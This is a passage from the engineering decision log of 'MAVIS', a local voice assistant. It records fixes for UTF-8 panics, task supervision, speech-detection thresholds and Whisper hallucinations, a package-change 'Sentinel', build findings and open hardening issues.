**Why:** An audit log that can be edited by the thing it audits is decoration. `AuditLog` exposes no update or delete method at all — not by convention, by absence.

### Problem · The audit log misreported its own outcomes
**Date:** found and fixed 2026-09-20
**Symptom:** Held actions were logged as `blocked_pending_confirmation`.
**Cause:** A comment from before the confirmation flow existed claimed actions needing confirmation were refused. The flow was then built directly below it, and a held action can go on to run — but the label never changed.
**Fix:** `held_for_confirmation`, closed by a second entry: `confirmed`, `declined` or `expired`.
**Why it mattered:** an append-only log that misreports what happened is worse than no log.

### Not built from the Phase 8 plan
- **Rollback** — built 2026-10-07, see §23.
- **Per-skill permissions** — blocked on Phase 9, which doesn't exist yet.
- **LLM second-pass risk** — replaced by static scoring (ADR-007).

---

## 9. Crash safety — the 2026-09-20 audit

A full audit of every line, run against a clone of the repository. Every claimed bug was **reproduced by compiling and running it**, not asserted from reading.

### 9.1 · Problem · Three UTF-8 panics — the likely cause of "it doesn't respond"
**Symptom:** Across several sessions, MAVIS would stop answering. Restarting fixed it. *"It didn't work the first time. Then I ran it again, it worked."*
**Actual cause:** Three places sliced strings by **byte** index:

| Where | Code | Input |
|---|---|---|
| `planner.rs` `strip_address` | `t[..prefix.len()]` | every transcription |
| `context_engine.rs` | `s[..s.len().min(20)]` | clipboard contents |
| `safety/mod.rs` `summarise` | `&what[..what.len().min(120)]` | spoken text |

Rust panics if that byte falls inside a multi-byte character. Whisper emits them routinely — curly apostrophes (the STT engine already normalises `U+2019`), em-dashes, `é` — and the clipboard can contain anything. Proven:
```
strip_address("ééé mavis open firefox") → PANIC: byte index 5 is inside 'é' (bytes 4..6)
```
**Why it looked like "doesn't respond" rather than a crash:** see 9.2.
**Fix:** `util::truncate_bytes` backs off to the nearest character boundary; `strip_address` uses `str::get(..n)`, where a non-boundary correctly means "doesn't match".
**Evidence:** **Proven** during the audit. An end-to-end test published the bad transcription *then* an ordinary command, and asserted a plan still came out. Against the old planner it failed — `byte index 5 is not a char boundary`, and the follow-up command was never answered. Against the new one it passed. That test isn't in the repository (see §12); the unit tests for each fix are, including 14 in `planner.rs` covering non-ASCII input.
**Lesson:** the same class of bug was fixed once before, on 2026-09-02 (§5), as a single instance. Nobody searched for siblings. On 2026-09-20 a single `grep` for byte-slice patterns found all three.

### 9.2 · Problem · A panic silently amputated a subsystem
**Actual cause:** A panic in a `tokio::spawn`ed task ends only that task. `if let Err(e) = handle_event(...)` catches errors, not panics. So the planner's task quietly completed, the process kept running, and nothing logged it. MAVIS still listened, still transcribed, still animated the orb — and nobody was left to plan.
**Fix:** ADR-009 supervision.
**Evidence:** Proven. Four tests: restarts after a panic, gives up after 5, does not restart a clean exit, does not restart during shutdown.

### 9.3 · Problem · One panic could take down the whole process
**Cause:** `EventBus::publish` did `self.sender.lock().unwrap()`. If any thread panicked while holding that lock — including the cpal audio callback thread, which publishes from outside tokio — the mutex was poisoned, and **every subsequent publish in the process panicked**. `subscribe()` also used `.expect("EventBus already closed")`.
**Fix:** Recover the guard from poison; after close, `subscribe()` returns an already-closed receiver so callers take their normal shutdown path. Adds `is_open()`.
**Evidence:** Proven. A test spawns a thread that panics while holding the lock, then asserts the bus still works.

### 9.4 · Problem · A deadlock in the audio thread
**Cause:**
```rust
if let Ok(mut g) = vad.lock() { g.reset(); }
else if let Err(p) = vad.lock() { p.into_inner().reset(); }
```
The crate is edition 2021, where an `if let` scrutinee temporary lives until the end of the *whole* if/else chain. In the `Err` arm, the first lock's `PoisonError` — which owns the guard — was still alive when the second `lock()` ran. `std::sync::Mutex` is not reentrant.
**Fix:** The `match` form, which the same file already used twelve lines below.
**Evidence:** Reasoned from the language rules. Only reachable after a poisoning, so not observed in practice.

### Decision · No new dependencies, no new language features
**Why:** The fixes had to keep MAVIS building everywhere it already built. Nothing added to `Cargo.toml`; `is_char_boundary` and `str::get` date from Rust 1.9 and 1.20.

### Decision · Supervision covers the context poller too
**Why:** The poller parses niri, sway, Hyprland and X11 output, and those formats drift between versions and distributions. On an older distribution's sway, a parse panic used to remove context awareness for the rest of the session.

---

## 10. System Sentinel — Phase 8.5

### Context · Why this exists
A `pacman -Syu` pulled in **Hyprland** as a dependency of a DMS shell update, on a machine that runs niri. It took days to notice. Hyprland wasn't the problem — but if it had been something corrupted, or something that compromised privacy, the delay would have mattered. This is a problem of **awareness**, not detection.

### Decision · Phase 8.5, alongside safety
**Why:** Phase 8 audits what *MAVIS* does. The Sentinel audits what happened *to the machine*. Same shape as the safety layer on purpose: a static classifier, an append-only record, no LLM in the judgement path.

### Decision · No malware verdicts
See ADR-010.

### Decision · Read the package manager's transaction log, not a package-list diff
**Decision:** `/var/log/pacman.log`, `/var/log/dpkg.log`, `/var/log/dnf.rpm.log`.
**Why:** Two things a diff of "installed now" against "installed last time" cannot do: the log carries the real timestamp, so MAVIS can say "your update on Thursday"; and it distinguishes a brand-new package from a version bump. On Debian a single token does it — `install foo <none> 1.2.3`, where `<none>` means the package wasn't there before. All three logs are world-readable; no root needed.

### Decision · "Didn't ask for it" is the signal
**Decision:** A newly installed package that is absent from the manager's explicit set (`pacman -Qeq`, `apt-mark showmanual`, `dnf repoquery --userinstalled`) arrived as someone else's dependency — the Hyprland case. It is **Notable**. Upgrades are **Routine** and never spoken.
**Safety valve:** if the explicit-set query fails, everything is treated as requested. A broken query produces silence, not a flood of false alarms.

### Decision · Severity is static
**Why:** The same reason as ADR-007. A model that misjudges severity either cries wolf until the user stops listening, or stays quiet about the one change that mattered. Both failures are silent.
**Tiers:** Routine — recorded, never announced. Notable — spoken next time the user talks to MAVIS. Critical — desktop notification immediately.

### Decision · Parsers are pure functions
**Why:** Text in, entries out. That is what allowed all three distributions' formats to be tested on a machine that has only one of them, and the Debian parser to be run against 675 KB of real history.

### Problem · Every Ubuntu machine would have raised a false alarm
**Date:** 2026-09-20
**Symptom:** Run against a real `dpkg.log`, the parser flagged three downgrades:
```
gcc-14-base : 14-20240412-0ubuntu1 -> 14.2.0-4ubuntu2~24.04.1
libgcc-s1   : 14-20240412-0ubuntu1 -> 14.2.0-4ubuntu2~24.04.1
libstdc++6  : 14-20240412-0ubuntu1 -> 14.2.0-4ubuntu2~24.04.1
```
**Actual cause:** Those are ordinary upgrades. The first version comparison discarded separators, so it compared `20240412` against `2`. In dpkg's real algorithm, the `-` against the `.` at that position decides it first.
**Why it mattered:** those packages are on *every* Ubuntu machine — the false alarm would have fired for every Debian-family user on first run.
**Fix:** Implement dpkg's comparison properly — alternating non-digit and digit runs, separators significant, `~` sorting below end-of-string, letters below other characters.
**Evidence:** **Measured.** 0 false downgrades across the same 1,172 real transactions, with the synthetic downgrade tests still passing — correct, not blinded. The three real version strings are permanent regression tests.

### Evidence · Arch parser against real lines
**Date:** 2026-09-20. Three genuine `installed` lines from the target machine parsed 3/3, hyphenated names intact, and the `+0545` timezone — a 45-minute offset, which trips naive parsers — converted correctly (`15:53:58+0545` → `10:08:58 UTC`).

### Decision · The first run is silent
**Context:** The target machine's log holds **2,079 transactions**.
**Decision:** On first run, everything is recorded but marked already-announced. Only changes from then on are reported.
**Why:** Announcing a machine's entire history the first time MAVIS starts is worse than saying nothing. Recording it anyway means "what changed last month?" works immediately.
**Evidence:** Measured — 1,172 transactions imported, 0 announced.

### Decision · One sentence per update, not per package
**Context:** **110 explicitly installed packages**, against roughly ten times that installed. On Arch, nearly everything is a dependency.
**Decision:** Changes are grouped back into the transaction that produced them — entries within 300 s from the same package manager — and each becomes one sentence: *"Your system update on Friday pulled in 3 packages you didn't ask for: hyprland, linux-firmware-amd and linux-firmware-ti."*
**Why:** A sentence per package would make MAVIS unbearable within a week. At that point the user stops listening, and the subsystem has failed at its only job.

### Decision · The watermark is a timestamp, not a byte offset
**Why:** Logs get rotated. After logrotate truncates the file, a byte offset points at nothing, or at the wrong place. A timestamp survives rotation.

### Problem · Entries written in the watermark's second were lost
**Date:** found and fixed 2026-09-20
**Cause:** The filter was strictly *after* the watermark. A big update writes its log lines over several minutes, and the mtime check makes it easy for a scan to land mid-transaction. If that scan set the watermark to `12:00:05` and pacman then wrote more lines stamped `12:00:05`, they were dropped — permanently, because they were discarded *before* being fingerprinted, so deduplication never saw them.
**How it was found:** while explaining what a watermark is. Not by a test, not by a user.
**Fix:** At-or-after, with the fingerprint doing the deduplication. Re-examining one second costs nothing.
**Evidence:** **Proven.** Against the old filter the regression test fails with `left: 0, right: 2`.

### Problem · A test that didn't guard its fix
**Date:** 2026-09-20
**What happened:** The first test for the watermark fix exercised `packages::entries_since` directly. Reverting `scan()` to the old filter would have left it green: it documented the behaviour without protecting it.
**Fix:** The rule was extracted into `fresh_since()`, which `scan()` calls and the test drives. The test was then run against the reverted code to confirm it fails.
**Lesson:** a regression test is only proven when it has been seen failing.

### Problem · A summary whose word order depended on the caller
**Cause:** `summarize()` preserved input order, while `summarize_all()` sorted through grouping. Same function, different sentences, depending on how the slice was assembled.
**Fix:** `summarize()` sorts internally, oldest first, so the sentence reads in the order things happened.

### Evidence · End-to-end on a live system
**Date:** 2026-09-20. Against a real `dpkg.log`: installed `cowsay` and `figlet`, which pulled in `libtext-charwidth-perl`.
```
Run 1  fresh store      1172 imported silently, 0 announced
Run 2  after install    3 changes detected, 1 spoken:
       "Your system update today pulled in libtext-charwidth-perl, which you didn't ask for."
Run 3  nothing changed  0 new, silent
```
It said nothing about the two packages that were asked for.

### Decision · Scanning costs one `stat()` per minute
**Why:** The log is re-read only when its modification time moves. Leaving the Sentinel on is effectively free.

### Decision · Critical changes go through the permission gate
**Why:** A `notify` action scores 0 and is approved without asking — but it still lands in `audit.db`. The Sentinel cannot become a back door to the executor.

### Decision · `SystemChange` stays out of working memory
**Why:** A large update would evict the conversation from the 50-slot ring — the failure §7 already fixed once.

### Decision · `dnf` queries run with `--cacheonly`
**Why:** A background scan must never stall on a slow mirror.

### Status · Step 2b — speaking — is built (2026-10-01)
See §19. Everything above still holds; 2b adds a reader, it doesn't change what is detected or how severe it is.

### Status · The RPM parser is unverified on real hardware
Written from the documented format and unit-tested, but never run against a live Fedora system. Marked `UNVERIFIED ON REAL HARDWARE` in the source. If a Fedora user sees something strange, suspect the parser first.

---

## 11. Orb UI

### Decision · `minifb` rather than raw Wayland
**Date:** Phase 1
**Why:** Fast to get a window on screen. Raw Wayland was planned for later and has not been built.

### Problem · The orb couldn't be dragged
**Date:** 2026-09-16
**Cause:** `MouseMode::Clamp` restricts the reported cursor position to the window's own 80×80 bounds, so a drag could never register movement past the edge.
**Fix:** `MouseMode::Pass`, and drag reduced to a delta.

### Decision · `MAVIS_ORB_POS=x,y` for placement
**Why:** So the orb can be parked in a corner while reading logs.
**Known limit:** native Wayland ignores client-requested window positions. The real fix is `wlr-layer-shell`, which is identified and not built. See §14.

### Decision · `MAVIS_ORB=off` exists — but not as advice
**Date:** 2026-09-16
**What happened:** It was suggested for a test run. The pushback was right: *"It was indicator if MAVIS was listening, processing or not responding."* The orb is the only live signal of what MAVIS is doing. The flag stays, for headless use only.

---

## 12. Process, tooling and build

### Decision · Complete files, not diffs
Every change is delivered as whole files. Less room for a mis-applied hunk.

### Decision · One commit per file, short messages
Subject lines stay under 72 characters, with at most a line or two of body. Consequence worth knowing: when a change is atomic across two files — adding an enum variant and the match arm that handles it — one-file-per-commit leaves an intermediate commit that doesn't compile. That was accepted knowingly.

### Decision · The end-to-end regression test was left out
**Date:** 2026-09-20
`tests/panic_recovery.rs` was offered and not taken. It is not needed to build or run MAVIS; it is the only test that exercises "a bad transcription must not stop MAVIS answering the *next* thing", and the only way to reproduce the §9.1 diagnosis independently. The unit tests for every individual fix were kept.

### Decision · Changes aren't pushed on the user's behalf
Work was prepared on a scratch branch and delivered as files, then committed and pushed by the user.

### Observed · Recommits for trailing newlines
On 2026-09-18 and 2026-09-21, some commits change only a file's final newline — an editor normalising the delivered files — and reuse the previous commit's message, which makes the history look duplicated. Harmless. A message like `chore: normalise trailing newlines` would make it obvious; an `end-of-file-fixer` pre-commit hook would stop it happening.

### Observed · One commit has the wrong subject line
`7e6ed8f` — the watermark fix — has the subject `timestamp. Filter at-or-after and let the fingerprint dedupe.`, which was the *third* line of the intended message; the first two were lost. The code in it is correct. It has been pushed, and rewriting published history isn't worth it for a message.

### Recommendation · Commit `Cargo.lock`
**Finding, 2026-09-21:** `Cargo.lock` is gitignored — beneath a comment noting that Cargo recommends committing it for binary crates. Every fresh clone therefore resolves whatever dependency versions are newest that day. Already visible: the target machine resolved `uuid 1.24.0`, a fresh clone `uuid 1.26.1`, from the same commit.
**Why it matters here:** the goal is that MAVIS builds as well on Debian as on Arch. An unpinned lock means the minimum Rust version drifts upward by itself, and a bad dependency release can break a fresh build on someone else's machine while the author's cached build keeps working.
**Status:** recommended, not done — it's the maintainer's call.

### Finding · The real minimum Rust version is 1.85
The README said 1.80. The locked dependency tree requires **1.85** (`getrandom 0.4.3`, `uuid`). Debian 12 ships rustc 1.63, so it needs `rustup`. Ubuntu 24.04's default `rustc` is 1.75, but it also offers versioned packages — `rustc-1.85` and newer — checked on a real 24.04 system rather than assumed; an earlier draft said Ubuntu couldn't build MAVIS from packages at all.

### Finding · Build dependencies, verified by removing them
**Date:** 2026-09-21
Established by uninstalling packages and rebuilding from clean, not by reading docs. Required: a C compiler (SQLite is compiled from source via rusqlite's `bundled` feature), `pkg-config`, and the ALSA headers — the build fails without `libasound2-dev`. **Not** required: X11 and Wayland headers. `minifb` loads those libraries with `dlopen` at runtime, so a Debian box builds without `libx11-dev`, `libxkbcommon-dev` or `libwayland-dev`. An earlier draft of the README listed all three.

### Finding · `cargo clippy` fails, and the pre-commit hook can't notice
The Definition of Done in `PHASES.md` says code passes `cargo clippy`. It doesn't: `executor.rs` has a loop clippy rejects as "never actually loops" (§14). The pre-commit hook runs only `ruff`, which skips every Rust commit, so nothing enforces it.
**Update 2026-09-22:** the loop is fixed (§15), so `cargo clippy` now passes with warnings only. The hook still doesn't run it.

### Finding · Versions and tags don't agree
**Date:** 2026-09-21
Only `v0.3.0-ai-worker` was ever tagged; `PHASES.md` had ticked boxes claiming `v0.1.0-foundation` and `v0.2.0-core-runtime`, which don't exist. The two halves also disagree: `mavis_core/Cargo.toml` says `0.1.0`, `mavis_worker/pyproject.toml` says `0.3.0`. Since the tag there have been 192 commits covering Phases 4 through 8.5. `CHANGELOG.md` now says all of this plainly; picking a version for the next tag is open.

### Decision · Remove the duplicate Python VAD and microphone code
**Date:** 2026-09-14
**Why:** `stt/mic.py` and `stt/vad.py` duplicated what the Rust side does — the Rust VAD is the single source of truth, and faster-whisper runs with `vad_filter=False` so the two never disagree. `app.py`, `main.py`, `bootstrap.py`, `core/events.py` and `core/lifecycle.py` were Phase 1 scaffold that nothing reached; the worker starts from `worker.py`.

### Problem · Uploaded logs arrived empty
Several log uploads arrived as empty files. Saving them as `.txt`, or sending screenshots, worked around it.

---

## 13. Mistakes and retractions

Kept so the same mistakes are recognisable next time.

| Date | What went wrong | What it taught |
|---|---|---|
| 09-02 | The echo fix was declared done while wiring two different flags | Verify on hardware, not in review |
| 09-02 | One UTF-8 panic fixed; three siblings left for 18 days | Fix the class — search for the pattern |
| 09-12 | "TTS is fire-and-forget" — claimed without reading the code | Read before diagnosing |
| 09-12 | 400 ms silence written, contradicting a 450 ms measurement | Check new values against the measurements they rest on |
| 09-14 | VAD energy logging removed, then badly needed | Keep diagnostics that separate "our bug" from "their setup" |
| 09-16 | `MAVIS_ORB=off` suggested for testing | The orb *is* the status indicator |
| 09-16→19 | Two fixes — recall `role='user'`, XDG discovery — written and never committed | Confirm a commit landed; don't assume |
| 09-19 | A 104→35 app regression blamed on the XDG change — which wasn't in that build | Establish what's actually running before blaming a change |
| 09-20 | Version comparison dropped separators; false alarm on every Ubuntu machine | Test against real data, not only fixtures |
| 09-20 | Watermark filter lost entries at its own boundary | Explaining a design out loud finds bugs |
| 09-20 | A regression test that couldn't fail | A test is proven only once it has been seen failing |
| 09-20 | A test assertion written for the wrong order | Check the helper's semantics — "seconds ago", not "seconds" |
| 09-20 | Mic gain 0.6 recommended without measuring it | A number without a measurement is a guess — label it as one |
| 09-22 | Fixed thresholds kept because they were "calibrated" — for one room, one gain, no fans | Calibration holds only under the conditions it was measured in |

---

## 14. Open issues

Known, recorded, not yet fixed. Roughly in the order they'd be felt.

**Verification still owed** *(as of 2026-09-30)*
- **Barge-in on real speakers**: talking over a reply, and MAVIS not interrupting itself. It did, on every reply, until the §17 fix — which has not been run since
- **"stop" / "quiet" / "cancel"** going silent without an answer
- **Any action launching on a real desktop.** Launches, searches and system control ran in the sandbox against stand-ins on 10-09 (§25); none has yet been seen on hardware
- `MAVIS_BARGE_IN=0`, `MAVIS_SPEECH_GATE=0`, `MAVIS_AUDIO_OUTPUT` — all added, none ever set
- GNOME crash fix on a real GNOME session
- Calendar has-events path (the calendar is empty)
- Windows and macOS app discovery; the RPM parser

**Latency and portability**
- First STT attempt waits up to 300 s, and utterances are processed one at a time
- A malformed STT reply is retried by re-running full transcription, up to 5 times
- Resampling has no anti-aliasing filter — a plausible contributor to mistranscriptions. Less often reached since 2026-09-22: 16 kHz is now preferred in any sample format, and 192 kHz devices are no longer opened at their maximum rate
- The VAD is still energy-based. It now follows the room, but speech only ~2× louder than steady noise can go unheard, and non-steady noise (typing, a video playing) can still start an utterance. Silero catches those on the worker side before Whisper sees them, so the cost is a wasted round trip rather than an invented sentence
- Barge-in needs the user to be about twice as loud as MAVIS's own voice in the microphone. Echo cancellation (PipeWire's `module-echo-cancel`) or headphones remove the problem entirely; without either, false pauses happen — they cost a pause, not the reply
- `n_gpu_layers` is 20 because full offload failed on 6 GB. Somewhere between 20 and 33 is probably faster and still fits — unmeasured
- **Capture arrives at 2.2–2.3× full scale.** The PipeWire source volume is 0.60, so the gain is upstream in ALSA — capture level or mic boost, unconfirmed. Whisper confidence sits at 0.37–0.77 because of it. The worker scales anything over 1.0 back to 0.95, which limits the damage without fixing it. **This is the first thing to chase.**
- Memory lives at `../memory`, relative to the working directory

**Security** *(the first four closed 2026-10-07, §23)*
- ~~`app` actions bypass shell risk scoring~~ — fixed
- ~~Worker socket is `0666`~~ — now `0600`. It is still in `/tmp` under a fixed name; another local user can't connect, but could squat the name before MAVIS starts and stop the worker launching
- ~~`"ok"` counts as consent~~ — fixed
- ~~Fixed temp WAV paths in `/tmp`~~ — moved to the user's runtime directory
- `kill -15 <pid>` can hit a reused PID. The PID is cleared the moment playback ends, so the window is microseconds; closing it properly means signalling from the task that owns the process, which touches barge-in and can't be tested without speakers
- The hotkey and browser sockets are also fixed names in `/tmp`

**Worker** *(all three closed 2026-10-08, §24)*
- ~~Idle unload can race an in-flight inference; `WorkerServer.lock` guards nothing~~ — fixed
- ~~Ctrl+C removes the socket but never stops `serve_forever()`~~ — fixed
- ~~Dropped utterances under back-pressure aren't logged~~ — logged

**Dead code** *(removed 2026-10-08, §24)*
- ~~`EpisodicStore` is written, never read, never pruned~~
- ~~`MAVIS_ACTIVE_LISTEN` can't cross the process boundary it's meant to~~ — now a field in the request
- ~~Unused platform traits and fields: `AudioCapture`, `ScreenGrabber`, `LinuxScreen.wayland`, `parse_png_dimensions`, `_shutdown_tx`~~
- Still there on purpose: the Windows and macOS window and clipboard stubs, which Phase 12 fills in

**Not built**
- `wlr-layer-shell` for the orb on native Wayland
- Per-skill permissions (needs Phase 9). *(Tapping the orb to confirm was built 2026-10-08, §24.)*
- Sentinel: winget and XProtect (§22)

---

## 15. The 2026-09-22 live run

The first full run after the audit. Everything started, nothing panicked, the Sentinel imported 2,124 past pacman transactions silently as designed. But a single "hello MAVIS, can you hear me" took **60 seconds** to answer, and the answer was to a sentence the user never said. The log was read line by line; every problem found is below.

**Where the 60 s went:** listening 45 s · transcription 3 s · LLM 11 s · speech 5 s.

### Problem · MAVIS never heard the user stop talking
**Symptom:** `SPEECH START` at 08:44:28, then nothing until `FORCED END — hard ceiling` 45 s later. The utterance was ~2 s long.
**Actual cause:** The thresholds were effectively fixed. The noise floor could adapt, but it was capped at 0.045 and reset to 0.035 after every utterance, so the end threshold never rose above 0.06. With the mic at 0.6 (§4) and fans spinning up as the model loaded, the room itself sat above 0.06 — every frame read as speech. The same reset caused two more false starts: one second after the forced end, and the instant MAVIS finished speaking.
**Fix:** In `stt.rs`:
- The fixed thresholds stay as **minimums**, and a noise-relative part is added on top (1.8× the floor to start, 1.5× to end). In the quiet room both land below the minimums, so behaviour there is unchanged.
- The floor is **measured for the first second** of listening rather than assumed; it follows quiet quickly and noise slowly; it is **no longer capped at 0.045 or reset** between utterances.
- Energy is **smoothed** (~70 ms). Steady fan noise flickers above and below a threshold frame by frame, and a single loud frame used to reset the silence count.
- **Stuck detection:** real speech always dips between words. If the quietest moment in 2.7 s of "speech" is still above the end threshold, it's the room — the floor is re-measured from that moment and the utterance ends.
- The utterance's **tail is trimmed** to 300 ms after its last loud frame, so Whisper doesn't get seconds of fan noise to invent words from. An utterance that never rose above the start threshold for the room as now measured is dropped.
- Partial frames are **carried over** between audio callbacks instead of appended unanalysed.
- Hard ceiling **45 s → 30 s**.
**Why not a speech-trained VAD:** WebRTC VAD (`webrtc-vad` crate) was built and tried: on its most aggressive setting it still flagged loud hiss as speech, so it didn't clearly beat the energy approach at the one thing that failed. Silero needs ONNX Runtime in the Rust core. Neither has earned its dependency yet; both stay the next step (§14).
**Evidence:** Proven in simulation — five tests with synthetic room noise and speech, including a room that jumps from 0.03 to 0.10 mid-utterance (ends within ~1.5 s instead of 45 s) and noise wobbling ±90% frame to frame (no false utterances over a minute). A sweep showed ratios of 2.2× and 1.6× went deaf to speech only ~2.4× louder than the room, which is why 1.8× and 1.5× were chosen. **Not yet measured on the target machine.**

### Problem · "Thank you for watching, please subscribe…"
**Symptom:** The user said "hello MAVIS, can you hear me". The transcript added "Thank you for watching, please subscribe and hit the bell icon to get notified when I post new videos."
**Actual cause:** Whisper given ~40 s of fan noise fills it with the end of a YouTube video. `HALLUCINATION_DENYLIST` only dropped a transcript that was *entirely* a known phrase; real words came first, so the whole thing passed — and the LLM replied to it.
**Fix:** In `stt/engine.py`: outro phrases are matched **per sentence** and cut from the match onward (`OUTRO_PATTERNS`); segments Whisper itself flags as probably not speech (`no_speech_prob > 0.6` with `avg_logprob < -1.0`, or `compression_ratio > 2.4` — the thresholds from openai/whisper) are dropped individually. The VAD's tail trimming removes most of the noise that caused it in the first place.
**Evidence:** The exact transcript from the log now comes out as "Hello, Mavis. Mavis, can you hear me?" — tested against the function directly.
**Superseded the same day** by the next entry: a list of phrases to delete can never be finished.

### Decision · Detect speech instead of listing hallucinations
**Context:** Both `HALLUCINATION_DENYLIST` and the outro patterns above were lists of things Whisper had invented. Every new hallucination would need another entry — the list only grows, and it's always one step behind.
**Decision:** Remove both lists. Before transcribing, Silero VAD — a small neural network trained to tell speech from everything else — marks which parts of the audio are someone talking. If there are none, Whisper is never called. If there are, Whisper is given only those parts (`vad_filter=True`). Whisper can't invent words over noise it never hears.
**Why Silero, why here:** It ships inside faster-whisper, with onnxruntime, so it adds no dependency. Putting it in the Rust core instead would have meant adding ONNX Runtime there (§15, the VAD entry). The Rust energy VAD still decides when you've stopped talking; Silero decides what was speech.
**Reverses:** `vad_filter=False`, set 2026-08-15 to fix "empty transcripts". That was the same session that fixed a microphone routed to nothing and audio truncated over the socket (`PHASES.md` §4.5), so the filter was most likely being fed no speech — correctly finding none. Not provable now; `MAVIS_SPEECH_GATE=0` turns the gate off if real speech is ever dropped, and every drop is logged with the audio's length and peak.
**What's left of the old defences:** Whisper's own per-segment signals (`no_speech_prob`, `avg_logprob`, `compression_ratio`), the confidence gate, and repetition collapsing. None of them is a list.
**Evidence:** Tested with the real Silero model: 40 s each of white, pink, brown and fan-like noise at three levels — zero seconds reported as speech in all twelve. A spoken phrase mixed into the same noise was found with correct boundaries whenever it was audible (lost only when the noise was louder than the speech). Through `transcribe()`: 40 s of noise returned nothing without calling Whisper. Not tested with Whisper itself — the model download is blocked in the sandbox — so the first live run is the real check.

### Problem · An unpunctuated transcript came back empty
**Found while fixing the above.** The sentence-level de-duplication in `_deduplicate_repetition` walked `(sentence, punctuation)` pairs and stopped one element early, dropping any text after the last punctuation mark. "hello mavis can you hear me" became "", and "Hi. open firefox" lost the command. Whisper usually punctuates, which is how it went unnoticed.
**Fix:** Walk every element. **Evidence:** tested.

### Problem · 11 seconds to produce one sentence
**Actual cause:** The planner asked for up to 256 tokens and nothing stopped the model at a line break. It generated a paragraph; the worker then kept the first line, at most two sentences and 180 characters, and threw the rest away.
**Fix:** Generation is **streamed** and stopped as soon as it has produced everything post-processing would keep (`_reply_complete`, which mirrors `_post_process`'s rules exactly). `max_tokens` 256 → 96 as a backstop. And the fixed system prompt is **evaluated during warm-up**, which is requested the moment the user starts speaking — llama.cpp reuses that prefix, so prompt processing overlaps with the user talking.
**Why stream rather than a `"\n"` stop token:** the model sometimes opens with a newline, and a newline stop would then end generation before any text. `_post_process` had the same flaw — a leading newline made the kept "first line" empty — also fixed.
**Evidence:** Equivalence tested — for sample outputs, post-processing the early-stopped text gives exactly the same reply as post-processing the full generation. Real timing isn't measured yet; each reply now logs `Reply: N tokens in Xs (first token Ys)` so it will be.

### Decision · Whisper `patience` 2.0 → 1.0
**Why:** Patience widens beam search beyond `beam_size`. 1.0 is the standard setting; 2.0 roughly doubled decode time with no observed difference. Beam size stays at 5.

### Problem · "The user's name is Using"
**Actual cause:** "I'm …" and "I am …" were treated as introductions. They introduce a state far more often than a name. The name was also persisted in `working_memory.json`, so it came back every run.
**Fix:** Only "my name is …" and "call me …", matched as whole phrases. A name must be one word of letters and not a common English word. A stored name that fails these checks is discarded on load, which clears "Using".
**Why not extend the denylist again:** it had been extended five times (§5). Guessing every word that can follow "I'm" is a losing game; not treating "I'm" as an introduction ends it.
**Superseded the same day:** the first version of this fix still kept a word list. Replaced by the next entry.

### Decision · Recognise a name by how it's said, not by a list of non-names
**Decision:** No word list at all. A name is taken only when all of these hold:
1. An explicit introduction — "my name is X", "call me X", "I'm called X". Never "I'm X" or "I am X".
2. X ends its clause — nothing after it, or punctuation, or "and". Names come last; "call me back later" and "my name is not important" keep going.
3. The sentence isn't a question.
4. After "call me", X is capitalised as transcribed. Whisper capitalises proper nouns, so "call me maybe" and "call me back" come out lowercase. "My name is" is unambiguous enough to accept lowercase, which typed input needs.
Names stored by older builds carry no marker that they were learned this way, so they are dropped once on load, which clears "Using". A real name from before has to be said once more.
**Why this is enough:** MAVIS then uses the name, so a mistake is heard at once and corrected by saying the name again.
**Evidence:** Tested: seven introductions learned, twelve non-introductions rejected — including "I'm using the terminal", "Call me back later.", "What's my name is what I asked?" and the log's own "Hello, Mavis. Mavis, can you hear me?". Those tests were run and then left out of the repository at the maintainer's request — the codebase keeps no example sentences. If this rule set proves wrong in use, the next step is to let the model extract the name, or to drop extraction and rely on recall.

### Problem · MAVIS thought the user was looking at MAVIS
**Symptom:** `[active_window] The user is currently in unknown — "MAVIS"` and `[project] … MAVIS project at /home/…/MAVIS`.
**Actual cause:** The orb is a window and the compositor reported it as focused. Project detection then read the working directory of MAVIS's own process.
**Fix:** MAVIS's own windows are removed from the window list (by PID, or by the "MAVIS" title where no PID is reported). While the orb has focus, the user is taken to still be in the window they were in before.

### Problem · Every reply appeared twice in the prompt
**Symptom:** `[mavis] You called me Mavis earlier.` followed by `[plan] You called me Mavis earlier.`
**Cause:** The history included both the worker's response and the plan built from it.
**Fix:** History is built from plans only, labelled `mavis` (which the prompt's echo filter expects). The current utterance is also excluded from history and recall — depending on task order it could already be there, which put the user's message in the prompt twice.

### Decision · The clipboard is sent only when asked about
**Why:** It went into every prompt: noise the model had to ignore, and whatever happened to be copied — in the log, the launch command; in general, sometimes a password. With `MAVIS_CONTEXT_CLIPBOARD=1` it is now included only when the user mentions the clipboard, copying or pasting.

### Decision · Log context changes, not context polls
**Why:** `context injected — app=…, clipboard=…` was logged every 2 s, burying everything else, and printed the start of the clipboard into logs that get pasted into bug reports. Now logged only when it changes, with the clipboard as a character count.

### Problem · The speech fallback could never fall back
**Cause:** A missing `spd-say` returned an error straight out of the loop, so `espeak` was never tried — clippy's "never actually loops" (§12). `spd-say` also returned immediately, before speaking, so the microphone reopened while MAVIS talked.
**Fix:** Try `spd-say --wait`, then `espeak-ng`, then `espeak`; skip any that aren't installed or fail. `cargo clippy` now passes (warnings only).

### Decision · Accept integer-format microphones
**Why:** Some USB microphones and plain ALSA devices offer only 16- or 32-bit integer samples; MAVIS refused them with "unsupported sample format" and ran deaf. They are now converted at the edge. The input format is now chosen as: 32-bit float over integer, 16 kHz over anything else, then 48, 32 or 44.1 kHz — previously a device without 16 kHz float was opened at its maximum rate, which can be 192 kHz.

### Minor
- Kokoro is given its `repo_id` explicitly, silencing "Defaulting repo_id" on every load; two harmless torch warnings raised inside Kokoro's model code are suppressed during load only.
- `STT result: '…...'` no longer appends "..." to text that wasn't truncated.
- Removed the dead `SttHandle.tts_active` field.

### Not problems
- **35 apps, down from 104.** Most likely duplicates: the old build had no de-duplication, and the same `.desktop` file appears under several XDG directories. Unconfirmed; `find … | xargs -n1 basename | sort -u | wc -l` settles it.
- ALSA `/dev/dsp` messages are cpal probing the legacy OSS path; harmless.

---

## 16. The 2026-09-26 live run and barge-in

23 exchanges, two runs with a restart between them. The §15 fixes held: **2 s median** from the end of speech to MAVIS talking (was 60 s), replies of 8 tokens in 0.66 s median, listening ending 0.5–1 s after the user stopped every time, and **not one hallucinated sentence**. What the run exposed instead was that MAVIS had been *describing* actions it never performed.

### Problem · "Opening Firefox" — five times, nothing opened
**Symptom:** No `[app]` action appears anywhere in the log. Every "Opening Firefox." was the language model talking, including twice when the user hadn't asked for anything of the kind.
**Three causes, all in `match_action_intent`:**
1. The verb had to be the first word, so "Let's open Firefox" fell through to the model.
